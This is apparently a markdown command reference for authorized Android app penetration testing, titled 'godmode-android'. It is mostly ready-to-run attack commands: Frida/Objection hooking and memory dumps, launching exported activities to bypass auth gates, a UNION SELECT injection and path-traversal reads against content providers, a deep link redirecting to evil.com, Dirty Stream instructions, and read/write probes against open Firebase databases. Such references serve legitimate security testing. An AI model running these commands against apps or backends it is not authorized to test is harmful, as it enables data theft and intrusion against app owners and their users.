# Android Command Arsenal — `godmode-android`

Exhaustive, copy-paste command set for authorized Android app testing. Pick by surface; every block notes what it gives you and when to use it. `SKILL.md` carries the curated subset and the methodology — this is the long tail. Resilience-bypass (root/pinning/anti-tamper) hooks live in [`bypasses.md`](bypasses.md).

Legend: `com.target.app` = package under test; replace device paths/aliases as needed. Use burner test accounts and your own/in-scope device only.

---

## 1. APK acquisition & recon

```bash
# Locate + pull (incl. split APKs from AAB installs)
adb shell pm list packages | grep -i <vendor>
adb shell pm path com.target.app                 # all base + split paths
adb shell pm path com.target.app | sed 's/package://' | while read p; do adb pull "$p"; done
# Market pulls without the device
# (apkeep/apkpure/aurora store — client-provided build preferred; avoid repackaged mirrors)

# Fast manifest/permission overview (no full decompile)
aapt dump badging base.apk | egrep 'package|sdkVersion|uses-permission|launchable-activity'
aapt dump xmltree base.apk AndroidManifest.xml | less

# Merge split APKs for analysis
java -jar APKEditor.jar m -i ./splits_dir -o merged.apk     # REAndroid/APKEditor

# Identify packer / obfuscator / anti-analysis (RootBeer, DexGuard, etc.)
apkid -r base.apk
```

## 2. Decompile / static

```bash
jadx -d out_jadx base.apk                         # Java + resources + strings
jadx-gui base.apk                                 # interactive xref review
apktool d base.apk -o out_apktool                 # smali + decoded manifest + res/
# Secrets & backends
grep -rInE 'api[_-]?key|secret|token|password|AIza[0-9A-Za-z_-]{35}|-----BEGIN' out_jadx
grep -rInE 'firebaseio\.com|[a-z0-9-]+\.appspot\.com|supabase\.co|amazonaws\.com|project_id' out_jadx
# Exported components
grep -nE 'android:exported="true"|<activity|<service|<receiver|<provider' out_apktool/AndroidManifest.xml
grep -nE 'debuggable|allowBackup|usesCleartextTraffic|networkSecurityConfig' out_apktool/AndroidManifest.xml
# Native libs
for so in out_apktool/lib/*/*.so; do echo "== $so"; strings -a "$so" | egrep -i 'pinn|BoringSSL|jni|http'; done
# Automated first pass (leads, not findings)
# MobSF: docker run -it -p 8000:8000 opensecurity/mobile-security-framework-mobsf:latest
nuclei -u base.apk -t mobile/ 2>/dev/null || true
```

## 3. Dynamic lab setup

```bash
frida --version                                    # MUST match frida-server on device
# push + run matching frida-server as root
adb push frida-server-<ver>-android-arm64 /data/local/tmp/fs
adb shell "su -c 'chmod 755 /data/local/tmp/fs && /data/local/tmp/fs &'"
frida-ps -Uai                                      # installed + running apps over USB
# Non-rooted: inject the Frida gadget + resign
objection patchapk -s base.apk                     # produces instrumented, re-signed build
# Emulator (Android Studio AVD w/ Google APIs image is writable for system CA)
emulator -avd Pixel_API_34 -writable-system
```

## 4. Frida / Objection hooking

```bash
# --- Objection one-liners ---
objection -n com.target.app start
# inside the REPL:
#   android hooking list classes
#   android hooking search <keyword>                      # objection 1.12: one 'search' (--only-classes)
#   android hooking watch com.target.app.CryptoManager    # whole class
#   android hooking watch com.target.app.Login.doLogin --dump-args --dump-return
#   android heap search instances com.target.app.SessionManager
#   android keystore list
#   android intent launch_activity com.target.app/.SecretActivity
#   memory dump all app_memory.bin        # then strings for secrets

# --- Frida enumerate + trace ---
frida-trace -U -f com.target.app -j 'javax.crypto.Cipher!*'     # watch crypto calls
frida-trace -U -f com.target.app -i 'open*' -i 'strcmp'          # native libc trace
frida -U -n com.target.app -l dump-strings.js                    # custom instrumentation
# Dump loaded classes / methods for a keyword
frida -U -f com.target.app -e "Java.perform(()=>{Java.enumerateLoadedClasses({onMatch:x=>{if(x.includes('Pin'))console.log(x)},onComplete:()=>{}})})"
```

## 5. Exported components / intents

```bash
# Launch exported activity directly (auth-gate bypass if it renders an authed screen)
adb shell am start -n com.target.app/.SecretActivity
adb shell am start -n com.target.app/.SecretActivity --es key value --ez admin true
# Broadcast to an exported receiver (privileged action on attacker extras)
adb shell am broadcast -a com.target.ACTION --es cmd value -n com.target.app/.Recv
# Start an exported service
adb shell am startservice -n com.target.app/.ExportedService --es data x
# Intent redirection (confused deputy) — nested intent in extras forwarded under host identity
adb shell am start -n com.target.app/.ProxyActivity \
  --es forward_intent "content://com.target.app.private/secret"
```

## 6. Deep links / app links

```bash
# Fire a declared deep link; watch for unauth state change, open redirect, WebView XSS
adb shell am start -W -a android.intent.action.VIEW -d "myapp://reset?token=x&next=//evil.com" com.target.app
# Enumerate verified App Links (autoVerify) state
adb shell pm get-app-links com.target.app
adb shell pm verify-app-links --re-verify com.target.app
# Fuzz a path/param set
for p in admin debug reset pay webview; do adb shell am start -a android.intent.action.VIEW -d "myapp://$p?x=1" com.target.app; done
```

## 7. Content providers / Dirty Stream

```bash
adb shell content query --uri content://com.target.app.provider/users
adb shell content query --uri content://com.target.app.provider/users --where "1=1) UNION SELECT name,sql FROM sqlite_master-- -"
adb shell content read --uri content://com.target.app.provider/../../../databases/app.db   # traversal probe
adb shell content insert --uri content://com.target.app.provider/users --bind name:s:poc
# Dirty Stream: a FileProvider consumer that trusts the sender filename -> path traversal write.
# Build a malicious provider returning a display name like "../shared_prefs/evil.xml" and share to the target component.
```

## 8. Storage / keystore

```bash
adb shell "run-as com.target.app ls -R /data/data/com.target.app"        # own/debuggable build or rooted
adb exec-out run-as com.target.app cat shared_prefs/settings.xml
adb exec-out run-as com.target.app cat databases/app.db > app.db ; sqlite3 app.db .tables
adb shell "su -c 'ls -R /data/data/com.target.app'"                      # rooted
# External/cache leakage
adb shell ls -R /sdcard/Android/data/com.target.app
# Live secret leakage in logs during use
adb logcat | grep -iE 'token|password|authorization|bearer|secret'
# Keystore review (hardware-backed? auth-bound?)
objection -n com.target.app start -s "android keystore list"
```

## 9. Drozer (legacy but still useful for IPC)

```bash
adb forward tcp:31415 tcp:31415
drozer console connect
# run app.package.attacksurface com.target.app
# run app.activity.info -a com.target.app
# run app.provider.finduri com.target.app
# run scanner.provider.injection -a com.target.app       # provider SQLi
# run scanner.provider.traversal -a com.target.app        # provider path traversal
```

## 10. Firebase / backend CRUD (authorized; plant+delete a benign canary only)

```bash
curl -s "https://<project>.firebaseio.com/.json"                                   # RTDB open read
curl -s -X PUT -d '{"godmode_poc":"authorized-test"}' "https://<project>.firebaseio.com/godmode_poc.json"  # open write
curl -s -X DELETE "https://<project>.firebaseio.com/godmode_poc.json"              # clean up canary
curl -s "https://firestore.googleapis.com/v1/projects/<project>/databases/(default)/documents/<collection>"  # Firestore no-rules
curl -s "https://firebasestorage.googleapis.com/v0/b/<project>.appspot.com/o"      # Storage bucket list
# Then: decrypted API traffic == normal web/API target (godmode-sqli, IDOR, broken authz).
```
